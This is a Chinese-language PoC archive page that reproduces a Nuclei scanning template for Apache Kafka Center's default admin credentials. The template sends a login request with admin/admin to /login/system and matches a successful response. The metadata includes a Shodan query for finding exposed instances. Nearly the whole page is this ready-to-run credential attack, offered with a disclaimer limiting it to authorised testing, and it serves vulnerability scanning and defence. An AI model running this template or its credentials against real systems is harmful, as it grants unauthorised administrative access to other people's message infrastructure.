---
title: 'kafka-center-default-login: Apache Kafka Center Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Kafka Center
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/kafka-center-default-login.yaml
biupoc_url: https://poc.biu.life/ti/k5mW3a_YR4lCGpWm6Rdg8terR6ClnQpos-Ab7m5Yb4cddGQUuyUAT2zl_IlKNMIG4NXpQpwPuG8PkBgkl6hl-mPzE_i7CJJuL70
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/kafka_center_default_login/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.2
- https://docs.escape.tech/documentation/reference/vulnerabilities/karaf_default_login/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# kafka-center-default-login: Apache Kafka Center Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k5mW3a_YR4lCGpWm6Rdg8terR6ClnQpos-Ab7m5Yb4cddGQUuyUAT2zl_IlKNMIG4NXpQpwPuG8PkBgkl6hl-mPzE_i7CJJuL70) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Kafka Center
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Kafka Center default admin credentials were discovered.

## PoC

```yaml
id: kafka-center-default-login

info:
  name: Apache Kafka Center Default Login
  author: dhiyaneshDK
  severity: high
  description: Apache Kafka Center default admin credentials were discovered.
  reference:
    - https://developer.ibm.com/tutorials/kafka-authn-authz/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    shodan-query: http.title:"Kafka Center"
  tags: kafka,default-login,vuln

http:
  - raw:
      - |
        POST /login/system HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"name":"{{username}}","password":"{{password}}","checkbox":false}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"code":200'
          - '"name":"admin"'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220609cdeb4459d42fece360c36fa819c613c5dbc15f29d174cd57b9dfa391202ee0220792a6c2237d17cc00c66130943ee167ca104b45bb0b17a5951fee47875d1ed0c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kafka-center-default-login-apache-kafka-center-default-login.yaml`](../../pocs/2025/2025_kafka-center-default-login-apache-kafka-center-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/kafka-center-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/kafka_center_default_login/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.2
- https://docs.escape.tech/documentation/reference/vulnerabilities/karaf_default_login/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
